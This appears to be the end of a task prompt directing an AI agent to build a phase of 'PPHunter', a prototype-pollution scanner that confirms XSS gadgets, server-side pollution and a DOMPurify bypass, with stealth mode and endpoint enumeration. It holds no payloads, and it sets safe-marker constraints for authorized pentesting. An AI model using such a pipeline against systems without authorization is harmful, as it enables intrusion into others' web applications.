   - At least 1 XSS gadget CONFIRMED via dialog capture
   - At least 1 SSPP technique CONFIRMED
   - At least 1 WebSocket surface CONFIRMED
   - DOMPurify bypass CONFIRMED on Lab
   - All findings have `confirmation_evidence` with screenshots

3. Single command `python -m pphunter http://127.0.0.1:{LAB_PORT}` runs without error and
   produces a report with `summary.total_confirmed_findings >= 3`

4. Report HTML contains inline screenshots of confirmed gadgets firing

5. Disclosure ZIP contains `evidence/CSPP-001/confirmation.png`

6. `endpoint_enumerator.py` finds at least 3 endpoints from Lab using discovery methods

When all conditions met, output:
- Full pytest output
- Total test count across all 6 phases
- The terminal output of the single-command run against Lab
- List of files in the generated disclosure ZIP
- Any limitations or known issues

---

## CONSTRAINTS

All prior constraints carry forward plus:

- `gadget_confirmer.py` ALWAYS calls `dialog.dismiss()` — never `dialog.accept()`
- Screenshots capture viewport only — never full page (may contain sensitive data)
- XSS marker is a UUID — never `document.cookie`, never `document.domain` alone
- DOM mutation observer and property hooks are ALWAYS removed after use
- `endpoint_enumerator.py` uses HEAD requests only for probing — never GET
- Wayback CDX is the only external service called during enumeration — and only when
  explicitly enabled via `--wayback` flag (off by default to avoid external dependencies)
- `interactsh_client.py` falls back to local mock when server is unreachable — tests
  never make real external network calls
- `tldextract` is the only new dependency added in Phase 6
- All confirmation methods use safe marker payloads — no cookie access, no data exfiltration,
  no command strings with real system impact
- Every confirmation that fails returns `confirmed=False` cleanly — never raises an exception
  that would halt the pipeline
The confirmation engine is the entire point. Every prior phase was building toward this. The three-stage pipeline — discover, detect, confirm — is what separates a professional pentest report from a scanner dump. Stage 3 did not exist before Phase 6. Now when PPHunter says "XSS confirmed," it means Playwright's dialog handler captured an alert with a UUID marker, a screenshot exists, and the timestamp is in the evidence bundle. That is what triagers need to close a finding as valid instead of informational.
The property access hooker is the most technically novel piece. Rather than guessing which gadgets might fire, it instruments the prototype chain before page load and logs every time a dangerous property is accessed during normal page execution. If transport_url gets accessed from Object.prototype during the app's normal initialization flow, that is a live gadget candidate with a stack trace proving it. The static DOM sink scanner finds patterns in bundles. The access hooker confirms they actually execute at runtime. Together they eliminate the "theoretically viable" language from your reports.
Single command entry point resolves the usability requirement. pphunter https://app.example.com with no other flags runs the complete pipeline. Scope is inferred from the registered domain. Rate limiting and stealth mode activate automatically based on the profiler output. Every format is generated. The disclosure ZIP is always created. The only time you need flags is for auth credentials or a specific OOB server.
The confirmation constraints are intentional and important. Every confirmation method uses a UUID marker, not document.domain or cookie access. Dialogs are always dismissed, never accepted. Screenshots capture viewport only. DOM hooks are always removed after collection. These keep the tool firmly on the confirm side of the confirm-vs-exploit line — which is the right place for a tool running against targets under FaustShield authorization agreements.

Begin with Step 0.
